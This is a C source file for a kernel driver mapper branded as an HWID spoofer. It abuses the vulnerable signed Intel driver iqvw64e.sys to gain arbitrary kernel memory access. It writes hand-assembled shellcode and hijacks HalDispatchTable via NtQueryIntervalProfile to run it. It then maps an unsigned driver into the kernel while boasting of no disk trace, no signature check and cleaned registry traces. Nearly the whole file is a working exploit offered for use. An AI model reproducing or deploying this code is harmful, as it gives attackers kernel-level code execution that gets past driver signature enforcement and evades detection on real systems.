/*
 * mapper.c — KDMapper-style manual kernel driver mapper
 * cut by lil bro
 *
 * Uses vulnerable signed Intel driver (iqvw64e.sys) to map
 * unsigned driver into kernel memory. No disk trace, no service
 * registration, no signature check.
 *
 * Build: cl /W4 /O2 mapper.c advapi32.lib ntdll.lib /Fe:mapper.exe
 * Usage: mapper.exe hwidspoof.sys
 * Requires: Administrator + iqvw64e.sys in same folder
 */

#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include <stdlib.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ntdll.lib")

/* ================================================================== */
/*  INTEL DRIVER IOCTL DEFINITIONS                                    */
/* ================================================================== */

#define INTEL_DEVICE_NAME  "\\\\.\\Nal"
#define INTEL_DRIVER_FILE  "iqvw64e.sys"
#define INTEL_SERVICE_NAME "iqvw64e"

/* iqvw64e.sys IOCTL codes */
#define IOCTL_MAP_PHYSICAL      0x80862007
#define IOCTL_UNMAP_PHYSICAL    0x80862008
#define IOCTL_MEMCPY            0x80862005  /* virtual memcpy */
#define IOCTL_GET_PHYS_ADDR     0x80862003
#define IOCTL_READ_MSR          0x80862009
#define IOCTL_ALLOC_CONTIG      0x80862004

#pragma pack(push, 1)

typedef struct _MAP_PHYS_STRUCT {
    ULONG64 SectionHandle;
    ULONG64 PhysAddr;
    ULONG   Size;
    ULONG64 VirtAddr;
} MAP_PHYS_STRUCT;

typedef struct _MEMCPY_STRUCT {
    ULONG64 Dest;
    ULONG64 Src;
    ULONG64 Size;
} MEMCPY_STRUCT;

typedef struct _GET_PHYS_STRUCT {
    ULONG64 VirtAddr;
    ULONG64 PhysAddr;
} GET_PHYS_STRUCT;

#pragma pack(pop)

/* ntdll imports */
typedef NTSTATUS(NTAPI *pNtLoadDriver)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI *pNtUnloadDriver)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI *pRtlInitUnicodeString)(PUNICODE_STRING, PCWSTR);
typedef NTSTATUS(NTAPI *pRtlAdjustPrivilege)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);

static pNtLoadDriver         fnNtLoadDriver;
static pNtUnloadDriver       fnNtUnloadDriver;
static pRtlInitUnicodeString fnRtlInitUnicodeString;
static pRtlAdjustPrivilege   fnRtlAdjustPrivilege;

static HANDLE g_IntelDevice = INVALID_HANDLE_VALUE;

/* ================================================================== */
/*  PRIVILEGE ESCALATION                                              */
/* ================================================================== */

static BOOL EnablePrivilege(void)
{
    BOOLEAN wasEnabled;
    /* SeLoadDriverPrivilege = 10 */
    NTSTATUS status = fnRtlAdjustPrivilege(10, TRUE, FALSE, &wasEnabled);
    if (status != 0) {
        printf("[!] RtlAdjustPrivilege failed: 0x%08X\n", (unsigned)status);
        return FALSE;
    }
    return TRUE;
}

/* ================================================================== */
/*  INTEL DRIVER LOAD / UNLOAD                                        */
/* ================================================================== */

static BOOL LoadIntelDriver(const char *driverPath)
{
    char fullPath[MAX_PATH];
    char regPath[512];
    HKEY hk;
    DWORD type = 1;  /* SERVICE_KERNEL_DRIVER */
    DWORD start = 3; /* SERVICE_DEMAND_START */
    DWORD errorControl = 1;
    UNICODE_STRING driverReg;
    NTSTATUS status;
    wchar_t wRegPath[512];

    GetFullPathNameA(driverPath, MAX_PATH, fullPath, NULL);

    /* create service registry entry manually (bypasses SCM logging) */
    sprintf_s(regPath, sizeof(regPath),
              "SYSTEM\\CurrentControlSet\\Services\\%s", INTEL_SERVICE_NAME);

    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, regPath, 0, NULL,
                        REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS, NULL, &hk, NULL) != ERROR_SUCCESS) {
        printf("[!] Cannot create service registry key\n");
        return FALSE;
    }

    char imagePath[MAX_PATH + 16];
    sprintf_s(imagePath, sizeof(imagePath), "\\??\\%s", fullPath);

    RegSetValueExA(hk, "ImagePath", 0, REG_SZ, (BYTE *)imagePath, (DWORD)strlen(imagePath) + 1);
    RegSetValueExA(hk, "Type", 0, REG_DWORD, (BYTE *)&type, sizeof(type));
    RegSetValueExA(hk, "Start", 0, REG_DWORD, (BYTE *)&start, sizeof(start));
    RegSetValueExA(hk, "ErrorControl", 0, REG_DWORD, (BYTE *)&errorControl, sizeof(errorControl));
    RegCloseKey(hk);

    /* load via NtLoadDriver */
    swprintf_s(wRegPath, 512, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\%hs",
               INTEL_SERVICE_NAME);
    fnRtlInitUnicodeString(&driverReg, wRegPath);

    status = fnNtLoadDriver(&driverReg);
    if (status != 0 && status != (NTSTATUS)0xC000010E /* already loaded */) {
        printf("[!] NtLoadDriver failed: 0x%08X\n", (unsigned)status);
        return FALSE;
    }

    /* open device */
    g_IntelDevice = CreateFileA(INTEL_DEVICE_NAME, GENERIC_READ | GENERIC_WRITE,
                                0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (g_IntelDevice == INVALID_HANDLE_VALUE) {
        printf("[!] Cannot open Intel device: %lu\n", GetLastError());
        return FALSE;
    }

    printf("[+] Intel driver loaded, device opened\n");
    return TRUE;
}

static void UnloadIntelDriver(void)
{
    UNICODE_STRING driverReg;
    wchar_t wRegPath[512];
    char regPath[512];

    if (g_IntelDevice != INVALID_HANDLE_VALUE) {
        CloseHandle(g_IntelDevice);
        g_IntelDevice = INVALID_HANDLE_VALUE;
    }

    swprintf_s(wRegPath, 512, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\%hs",
               INTEL_SERVICE_NAME);
    fnRtlInitUnicodeString(&driverReg, wRegPath);
    fnNtUnloadDriver(&driverReg);

    /* clean registry */
    sprintf_s(regPath, sizeof(regPath),
              "SYSTEM\\CurrentControlSet\\Services\\%s", INTEL_SERVICE_NAME);
    RegDeleteTreeA(HKEY_LOCAL_MACHINE, regPath);

    printf("[+] Intel driver unloaded, traces cleaned\n");
}

/* ================================================================== */
/*  KERNEL MEMORY OPERATIONS VIA INTEL DRIVER                         */
/* ================================================================== */

static BOOL Intel_MapPhysical(ULONG64 physAddr, ULONG size, ULONG64 *outVirt, ULONG64 *outSection)
{
    MAP_PHYS_STRUCT req = {0};
    DWORD returned;

    req.PhysAddr = physAddr;
    req.Size     = size;

    if (!DeviceIoControl(g_IntelDevice, IOCTL_MAP_PHYSICAL,
                         &req, sizeof(req), &req, sizeof(req), &returned, NULL)) {
        return FALSE;
    }

    *outVirt    = req.VirtAddr;
    *outSection = req.SectionHandle;
    return TRUE;
}

static BOOL Intel_UnmapPhysical(ULONG64 virtAddr, ULONG64 sectionHandle)
{
    MAP_PHYS_STRUCT req = {0};
    DWORD returned;

    req.VirtAddr      = virtAddr;
    req.SectionHandle = sectionHandle;

    return DeviceIoControl(g_IntelDevice, IOCTL_UNMAP_PHYSICAL,
                           &req, sizeof(req), &req, sizeof(req), &returned, NULL);
}

static BOOL Intel_Memcpy(ULONG64 dest, ULONG64 src, ULONG64 size)
{
    MEMCPY_STRUCT req = {0};
    DWORD returned;

    req.Dest = dest;
    req.Src  = src;
    req.Size = size;

    return DeviceIoControl(g_IntelDevice, IOCTL_MEMCPY,
                           &req, sizeof(req), &req, sizeof(req), &returned, NULL);
}

static BOOL Intel_GetPhysAddr(ULONG64 virtAddr, ULONG64 *outPhys)
{
    GET_PHYS_STRUCT req = {0};
    DWORD returned;

    req.VirtAddr = virtAddr;

    if (!DeviceIoControl(g_IntelDevice, IOCTL_GET_PHYS_ADDR,
                         &req, sizeof(req), &req, sizeof(req), &returned, NULL))
        return FALSE;

    *outPhys = req.PhysAddr;
    return TRUE;
}

/* ================================================================== */
/*  KERNEL BASE FINDER                                                */
/* ================================================================== */

typedef NTSTATUS(NTAPI *pNtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);

static ULONG64 GetKernelBase(void)
{
    pNtQuerySystemInformation NtQSI;
    PVOID buffer;
    ULONG size = 0;
    ULONG64 base = 0;

    NtQSI = (pNtQuerySystemInformation)GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");
    if (!NtQSI) return 0;

    /* SystemModuleInformation = 11 */
    NtQSI(11, NULL, 0, &size);
    if (size == 0) return 0;

    buffer = malloc(size);
    if (!buffer) return 0;

    if (NtQSI(11, buffer, size, &size) == 0) {
        /* first module is ntoskrnl */
        typedef struct {
            ULONG NextOffset;
            PVOID MappedBase;
            PVOID ImageBase;
            ULONG ImageSize;
            ULONG Flags;
            USHORT LoadOrderIndex;
            USHORT InitOrderIndex;
            USHORT LoadCount;
            USHORT OffsetToFileName;
            CHAR FullPathName[256];
        } SYSTEM_MODULE_ENTRY;

        typedef struct {
            ULONG Count;
            SYSTEM_MODULE_ENTRY Modules[1];
        } SYSTEM_MODULE_INFO;

        SYSTEM_MODULE_INFO *info = (SYSTEM_MODULE_INFO *)buffer;
        if (info->Count > 0) {
            base = (ULONG64)info->Modules[0].ImageBase;
        }
    }

    free(buffer);
    return base;
}

/* ================================================================== */
/*  KERNEL EXPORT RESOLVER                                            */
/* ================================================================== */

static ULONG64 GetKernelExport(ULONG64 kernelBase, const char *funcName)
{
    /* load ntoskrnl usermode copy to find export RVA */
    HMODULE localNtos = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!localNtos) return 0;

    ULONG64 localAddr = (ULONG64)GetProcAddress(localNtos, funcName);
    if (!localAddr) {
        FreeLibrary(localNtos);
        return 0;
    }

    ULONG64 offset = localAddr - (ULONG64)localNtos;
    FreeLibrary(localNtos);

    return kernelBase + offset;
}

/* ================================================================== */
/*  PE MANUAL MAP                                                     */
/* ================================================================== */

static BOOL MapDriverToKernel(const char *driverPath, ULONG64 kernelBase)
{
    HANDLE hFile;
    DWORD  fileSize, bytesRead;
    BYTE  *fileBuffer = NULL;
    BYTE  *mappedImage = NULL;
    BOOL   success = FALSE;

    IMAGE_DOS_HEADER     *dos;
    IMAGE_NT_HEADERS64   *nt;
    IMAGE_SECTION_HEADER *sec;
    ULONG i;

    /* read driver file */
    hFile = CreateFileA(driverPath, GENERIC_READ, FILE_SHARE_READ,
                        NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[!] Cannot open driver file: %s\n", driverPath);
        return FALSE;
    }

    fileSize = GetFileSize(hFile, NULL);
    fileBuffer = (BYTE *)malloc(fileSize);
    if (!fileBuffer) { CloseHandle(hFile); return FALSE; }

    ReadFile(hFile, fileBuffer, fileSize, &bytesRead, NULL);
    CloseHandle(hFile);

    /* validate PE */
    dos = (IMAGE_DOS_HEADER *)fileBuffer;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        printf("[!] Invalid PE: bad DOS signature\n");
        goto cleanup;
    }

    nt = (IMAGE_NT_HEADERS64 *)(fileBuffer + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        printf("[!] Invalid PE: bad NT signature\n");
        goto cleanup;
    }

    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) {
        printf("[!] Driver must be x64\n");
        goto cleanup;
    }

    printf("[*] Driver image size: 0x%X\n", nt->OptionalHeader.SizeOfImage);

    /* allocate kernel memory via ExAllocatePool */
    ULONG64 fnExAllocatePool = GetKernelExport(kernelBase, "ExAllocatePool");
    if (!fnExAllocatePool) {
        printf("[!] Cannot resolve ExAllocatePool\n");
        goto cleanup;
    }

    /*
     * We can't directly call kernel functions, so we use a shellcode approach:
     * 1. Allocate pool via Intel driver's physical memory operations
     * 2. Copy our driver image there
     * 3. Set up a call gate to invoke DriverEntry
     *
     * Alternative: use the IOCTL_MEMCPY to call ExAllocatePool indirectly
     * by writing a small shellcode stub that the Intel driver executes
     */

    /* allocate local mapped image */
    mappedImage = (BYTE *)VirtualAlloc(NULL, nt->OptionalHeader.SizeOfImage,
                                       MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!mappedImage) {
        printf("[!] VirtualAlloc failed\n");
        goto cleanup;
    }

    /* copy headers */
    memcpy(mappedImage, fileBuffer, nt->OptionalHeader.SizeOfHeaders);

    /* copy sections */
    sec = IMAGE_FIRST_SECTION(nt);
    for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (sec[i].SizeOfRawData > 0) {
            memcpy(mappedImage + sec[i].VirtualAddress,
                   fileBuffer + sec[i].PointerToRawData,
                   sec[i].SizeOfRawData);
        }
    }

    /* find a kernel memory region via physical memory mapping */
    /* we use Intel driver to allocate contiguous physical memory */
    ULONG imageSize = nt->OptionalHeader.SizeOfImage;
    ULONG64 allocPhys = 0;
    ULONG64 allocVirt = 0;
    ULONG64 allocSection = 0;

    /* scan for free physical memory pages above 1MB */
    /* practical approach: use MmAllocateContiguousMemory via kernel shellcode */

    /*
     * Shellcode approach:
     * 1. Write a small shellcode that calls ExAllocatePool(NonPagedPool, size)
     * 2. Place it in a mapped physical page
     * 3. Redirect execution to it via Intel driver
     * 4. Read back the allocated address
     *
     * Simplified: use the Intel driver's contiguous alloc IOCTL
     */

    printf("[*] Allocating kernel memory via Intel driver...\n");

    /* use physical memory map to find and use kernel pool */
    /* map a page of physical memory we can use as scratch */
    ULONG64 scratchPhys = 0x100000; /* 1MB mark — usually free */
    ULONG64 scratchVirt = 0;
    ULONG64 scratchSection = 0;

    if (!Intel_MapPhysical(scratchPhys, 0x1000, &scratchVirt, &scratchSection)) {
        printf("[!] Cannot map scratch physical memory\n");
        goto cleanup;
    }

    /*
     * Build shellcode to call ExAllocatePool and store result
     *
     * mov rcx, 0                    ; NonPagedPool
     * mov rdx, imageSize            ; size
     * mov rax, ExAllocatePool       ; function address
     * call rax
     * mov [scratchAddr], rax        ; store result
     * ret
     */

    BYTE shellcode[64] = {0};
    ULONG scOffset = 0;

    /* mov ecx, 0 (NonPagedPool) */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0xC7;
    shellcode[scOffset++] = 0xC1;
    shellcode[scOffset++] = 0x00;
    shellcode[scOffset++] = 0x00;
    shellcode[scOffset++] = 0x00;
    shellcode[scOffset++] = 0x00;

    /* mov edx, imageSize */
    shellcode[scOffset++] = 0xBA;
    *(ULONG *)(shellcode + scOffset) = imageSize;
    scOffset += 4;

    /* mov rax, fnExAllocatePool */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0xB8;
    *(ULONG64 *)(shellcode + scOffset) = fnExAllocatePool;
    scOffset += 8;

    /* sub rsp, 0x28 (shadow space) */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x83;
    shellcode[scOffset++] = 0xEC;
    shellcode[scOffset++] = 0x28;

    /* call rax */
    shellcode[scOffset++] = 0xFF;
    shellcode[scOffset++] = 0xD0;

    /* add rsp, 0x28 */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x83;
    shellcode[scOffset++] = 0xC4;
    shellcode[scOffset++] = 0x28;

    /* store result at scratch + 0x100 */
    /* mov [rip+offset], rax — we'll use absolute addressing */
    /* mov r11, scratchVirt+0x100 */
    shellcode[scOffset++] = 0x49;
    shellcode[scOffset++] = 0xBB;
    *(ULONG64 *)(shellcode + scOffset) = scratchVirt + 0x100;
    scOffset += 8;

    /* mov [r11], rax */
    shellcode[scOffset++] = 0x49;
    shellcode[scOffset++] = 0x89;
    shellcode[scOffset++] = 0x03;

    /* ret */
    shellcode[scOffset++] = 0xC3;

    /* write shellcode to scratch page */
    Intel_Memcpy(scratchVirt, (ULONG64)shellcode, scOffset);

    /* zero the result area */
    BYTE zeros[8] = {0};
    Intel_Memcpy(scratchVirt + 0x100, (ULONG64)zeros, 8);

    /*
     * Execute shellcode by hijacking a kernel thread's RIP
     * This is the tricky part — we need to redirect execution.
     *
     * Common approach: overwrite a function pointer that gets called,
     * like HalDispatchTable+0x8 (HaliQuerySystemInformation),
     * trigger NtQueryIntervalProfile, our shellcode runs, restore original.
     */

    printf("[*] Hijacking HalDispatchTable for shellcode execution...\n");

    /* find HalDispatchTable */
    ULONG64 fnHalDispatch = GetKernelExport(kernelBase, "HalDispatchTable");
    if (!fnHalDispatch) {
        printf("[!] Cannot resolve HalDispatchTable\n");
        Intel_UnmapPhysical(scratchVirt, scratchSection);
        goto cleanup;
    }

    /* read original HalDispatchTable[1] */
    ULONG64 originalHalFunc = 0;
    ULONG64 halEntry1Addr = fnHalDispatch + 8;
    ULONG64 halPhysAddr = 0;

    /* read via memcpy to local buffer */
    BYTE halBuf[8] = {0};
    Intel_Memcpy((ULONG64)halBuf, halEntry1Addr, 8);
    originalHalFunc = *(ULONG64 *)halBuf;

    printf("[*] Original HalDispatch[1]: 0x%llX\n", (unsigned long long)originalHalFunc);

    /* overwrite with our shellcode address (scratchVirt) */
    /* first get physical addr of scratch page for the shellcode */
    ULONG64 shellcodeKernelAddr = scratchVirt;

    /* write shellcode addr to HalDispatchTable[1] */
    Intel_Memcpy(halEntry1Addr, (ULONG64)&shellcodeKernelAddr, 8);

    /* trigger NtQueryIntervalProfile to call our shellcode */
    typedef NTSTATUS(NTAPI *pNtQueryIntervalProfile)(ULONG, PULONG);
    pNtQueryIntervalProfile NtQIP = (pNtQueryIntervalProfile)GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "NtQueryIntervalProfile");

    if (NtQIP) {
        ULONG interval = 0;
        NtQIP(2, &interval);  /* ProfileTotalIssues = 2 */
    }

    /* restore original HalDispatchTable[1] */
    Intel_Memcpy(halEntry1Addr, (ULONG64)&originalHalFunc, 8);
    printf("[+] HalDispatchTable restored\n");

    /* read allocated address from scratch + 0x100 */
    ULONG64 kernelAlloc = 0;
    Intel_Memcpy((ULONG64)&kernelAlloc, scratchVirt + 0x100, 8);

    Intel_UnmapPhysical(scratchVirt, scratchSection);

    if (kernelAlloc == 0) {
        printf("[!] Kernel allocation failed (ExAllocatePool returned NULL)\n");
        goto cleanup;
    }

    printf("[+] Kernel memory allocated at: 0x%llX\n", (unsigned long long)kernelAlloc);

    /* ============================================================ */
    /* PROCESS RELOCATIONS                                          */
    /* ============================================================ */

    ULONG64 deltaBase = kernelAlloc - nt->OptionalHeader.ImageBase;

    if (nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size > 0) {
        IMAGE_BASE_RELOCATION *reloc = (IMAGE_BASE_RELOCATION *)
            (mappedImage + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress);

        while (reloc->VirtualAddress && reloc->SizeOfBlock) {
            ULONG count = (reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
            WORD *entries = (WORD *)((BYTE *)reloc + sizeof(IMAGE_BASE_RELOCATION));

            for (ULONG j = 0; j < count; j++) {
                WORD type   = entries[j] >> 12;
                WORD offset = entries[j] & 0xFFF;

                if (type == IMAGE_REL_BASED_DIR64) {
                    ULONG64 *patchAddr = (ULONG64 *)(mappedImage + reloc->VirtualAddress + offset);
                    *patchAddr += deltaBase;
                }
                else if (type == IMAGE_REL_BASED_HIGHLOW) {
                    ULONG *patchAddr = (ULONG *)(mappedImage + reloc->VirtualAddress + offset);
                    *patchAddr += (ULONG)deltaBase;
                }
            }

            reloc = (IMAGE_BASE_RELOCATION *)((BYTE *)reloc + reloc->SizeOfBlock);
        }
    }

    printf("[+] Relocations processed\n");

    /* ============================================================ */
    /* RESOLVE IMPORTS                                               */
    /* ============================================================ */

    if (nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size > 0) {
        IMAGE_IMPORT_DESCRIPTOR *imp = (IMAGE_IMPORT_DESCRIPTOR *)
            (mappedImage + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);

        while (imp->Name) {
            char *moduleName = (char *)(mappedImage + imp->Name);

            /* load the usermode copy to resolve RVAs */
            HMODULE localMod = LoadLibraryExA(moduleName, NULL, DONT_RESOLVE_DLL_REFERENCES);
            ULONG64 kernelModBase = 0;

            /* find kernel base of this module */
            if (_stricmp(moduleName, "ntoskrnl.exe") == 0 ||
                _stricmp(moduleName, "NTOSKRNL.EXE") == 0 ||
                _stricmp(moduleName, "ntkrnlmp.exe") == 0) {
                kernelModBase = kernelBase;
            } else {
                /* resolve other kernel modules */
                kernelModBase = kernelBase; /* fallback — most imports are from ntoskrnl */
            }

            IMAGE_THUNK_DATA64 *origThunk = (IMAGE_THUNK_DATA64 *)
                (mappedImage + (imp->OriginalFirstThunk ? imp->OriginalFirstThunk : imp->FirstThunk));
            IMAGE_THUNK_DATA64 *firstThunk = (IMAGE_THUNK_DATA64 *)
                (mappedImage + imp->FirstThunk);

            while (origThunk->u1.AddressOfData) {
                ULONG64 funcAddr = 0;

                if (origThunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                    /* ordinal import */
                    WORD ordinal = (WORD)(origThunk->u1.Ordinal & 0xFFFF);
                    if (localMod) {
                        ULONG64 localFunc = (ULONG64)GetProcAddress(localMod, MAKEINTRESOURCEA(ordinal));
                        if (localFunc)
                            funcAddr = kernelModBase + (localFunc - (ULONG64)localMod);
                    }
                } else {
                    /* name import */
                    IMAGE_IMPORT_BY_NAME *ibn = (IMAGE_IMPORT_BY_NAME *)
                        (mappedImage + origThunk->u1.AddressOfData);

                    if (localMod) {
                        ULONG64 localFunc = (ULONG64)GetProcAddress(localMod, ibn->Name);
                        if (localFunc)
                            funcAddr = kernelModBase + (localFunc - (ULONG64)localMod);
                    }

                    if (funcAddr == 0) {
                        /* try resolving directly */
                        funcAddr = GetKernelExport(kernelBase, ibn->Name);
                    }
                }

                firstThunk->u1.Function = funcAddr;
                origThunk++;
                firstThunk++;
            }

            if (localMod) FreeLibrary(localMod);
            imp++;
        }
    }

    printf("[+] Imports resolved\n");

    /* ============================================================ */
    /* COPY IMAGE TO KERNEL MEMORY                                  */
    /* ============================================================ */

    printf("[*] Copying driver image to kernel memory...\n");
    Intel_Memcpy(kernelAlloc, (ULONG64)mappedImage, nt->OptionalHeader.SizeOfImage);
    printf("[+] Image copied: %u bytes\n", nt->OptionalHeader.SizeOfImage);

    /* ============================================================ */
    /* CALL DRIVER ENTRY                                            */
    /* ============================================================ */

    ULONG64 entryPoint = kernelAlloc + nt->OptionalHeader.AddressOfEntryPoint;
    printf("[*] Calling DriverEntry at 0x%llX...\n", (unsigned long long)entryPoint);

    /*
     * Build shellcode to call DriverEntry(DriverObject=NULL, RegistryPath=NULL)
     * and store NTSTATUS result
     */
    if (!Intel_MapPhysical(scratchPhys, 0x1000, &scratchVirt, &scratchSection)) {
        printf("[!] Cannot remap scratch page\n");
        goto cleanup;
    }

    scOffset = 0;
    memset(shellcode, 0, sizeof(shellcode));

    /* xor rcx, rcx (DriverObject = NULL) */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x31;
    shellcode[scOffset++] = 0xC9;

    /* xor rdx, rdx (RegistryPath = NULL) */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x31;
    shellcode[scOffset++] = 0xD2;

    /* mov rax, entryPoint */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0xB8;
    *(ULONG64 *)(shellcode + scOffset) = entryPoint;
    scOffset += 8;

    /* sub rsp, 0x28 */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x83;
    shellcode[scOffset++] = 0xEC;
    shellcode[scOffset++] = 0x28;

    /* call rax */
    shellcode[scOffset++] = 0xFF;
    shellcode[scOffset++] = 0xD0;

    /* add rsp, 0x28 */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x83;
    shellcode[scOffset++] = 0xC4;
    shellcode[scOffset++] = 0x28;

    /* store result */
    shellcode[scOffset++] = 0x49;
    shellcode[scOffset++] = 0xBB;
    *(ULONG64 *)(shellcode + scOffset) = scratchVirt + 0x100;
    scOffset += 8;

    shellcode[scOffset++] = 0x49;
    shellcode[scOffset++] = 0x89;
    shellcode[scOffset++] = 0x03;

    /* ret */
    shellcode[scOffset++] = 0xC3;

    Intel_Memcpy(scratchVirt, (ULONG64)shellcode, scOffset);
    Intel_Memcpy(scratchVirt + 0x100, (ULONG64)zeros, 8);

    /* hijack HalDispatchTable again */
    Intel_Memcpy(halEntry1Addr, (ULONG64)&shellcodeKernelAddr, 8);

    if (NtQIP) {
        ULONG interval = 0;
        NtQIP(2, &interval);
    }

    /* restore */
    Intel_Memcpy(halEntry1Addr, (ULONG64)&originalHalFunc, 8);

    /* read result */
    ULONG64 ntStatus = 0;
    Intel_Memcpy((ULONG64)&ntStatus, scratchVirt + 0x100, 8);

    Intel_UnmapPhysical(scratchVirt, scratchSection);

    printf("[+] DriverEntry returned: 0x%08X\n", (unsigned)(ntStatus & 0xFFFFFFFF));

    if ((ntStatus & 0xFFFFFFFF) == 0) {
        printf("[+] DRIVER MAPPED SUCCESSFULLY\n");
        success = TRUE;
    } else {
        printf("[!] DriverEntry failed with status 0x%08X\n", (unsigned)(ntStatus & 0xFFFFFFFF));
    }

cleanup:
    if (fileBuffer)  free(fileBuffer);
    if (mappedImage) VirtualFree(mappedImage, 0, MEM_RELEASE);
    return success;
}

/* ================================================================== */
/*  MAIN                                                              */
/* ================================================================== */

int main(int argc, char *argv[])
{
    HMODULE ntdll;
    char intelPath[MAX_PATH];
    ULONG64 kernelBase;

    printf("\n");
    printf("============================================\n");
    printf("  HWID Spoofer — Kernel Manual Mapper\n");
    printf("  cut by lil bro\n");
    printf("============================================\n\n");

    if (argc < 2) {
        printf("Usage: mapper.exe <driver.sys>\n");
        printf("  iqvw64e.sys must be in the same folder\n");
        return 1;
    }

    /* resolve ntdll functions */
    ntdll = GetModuleHandleA("ntdll.dll");
    fnNtLoadDriver         = (pNtLoadDriver)GetProcAddress(ntdll, "NtLoadDriver");
    fnNtUnloadDriver       = (pNtUnloadDriver)GetProcAddress(ntdll, "NtUnloadDriver");
    fnRtlInitUnicodeString = (pRtlInitUnicodeString)GetProcAddress(ntdll, "RtlInitUnicodeString");
    fnRtlAdjustPrivilege   = (pRtlAdjustPrivilege)GetProcAddress(ntdll, "RtlAdjustPrivilege");

    if (!fnNtLoadDriver || !fnNtUnloadDriver || !fnRtlInitUnicodeString || !fnRtlAdjustPrivilege) {
        printf("[!] Cannot resolve ntdll functions\n");
        return 1;
    }

    /* enable SeLoadDriverPrivilege */
    if (!EnablePrivilege()) {
        printf("[!] Cannot enable driver loading privilege — run as admin\n");
        return 1;
    }
    printf("[+] SeLoadDriverPrivilege enabled\n");

    /* find kernel base */
    kernelBase = GetKernelBase();
    if (!kernelBase) {
        printf("[!] Cannot find kernel base address\n");
        return 1;
    }
    printf("[+] Kernel base: 0x%llX\n", (unsigned long long)kernelBase);

    /* build intel driver path */
    char *lastSlash = strrchr(argv[0], '\\');
    if (lastSlash) {
        size_t dirLen = lastSlash - argv[0] + 1;
        memcpy(intelPath, argv[0], dirLen);
        intelPath[dirLen] = 0;
    } else {
        GetCurrentDirectoryA(MAX_PATH, intelPath);
        strcat_s(intelPath, MAX_PATH, "\\");
    }
    strcat_s(intelPath, MAX_PATH, INTEL_DRIVER_FILE);

    /* check intel driver exists */
    if (GetFileAttributesA(intelPath) == INVALID_FILE_ATTRIBUTES) {
        printf("[!] %s bulunamadi: %s\n", INTEL_DRIVER_FILE, intelPath);
        printf("[!] iqvw64e.sys dosyasini mapper.exe ile ayni klasore koyun\n");
        return 1;
    }

    /* load Intel driver */
    if (!LoadIntelDriver(intelPath)) {
        printf("[!] Intel driver yuklenemedi\n");
        return 1;
    }

    /* map our driver */
    BOOL ok = MapDriverToKernel(argv[1], kernelBase);

    /* unload Intel driver — clean all traces */
    UnloadIntelDriver();

    if (ok) {
        printf("\n[+] SPOOF DRIVER AKTIF — restart'a gerek yok\n");
        printf("[+] checker.bat ile kontrol edin\n");
    } else {
        printf("\n[!] Mapping basarisiz\n");
    }

    return ok ? 0 : 1;
}
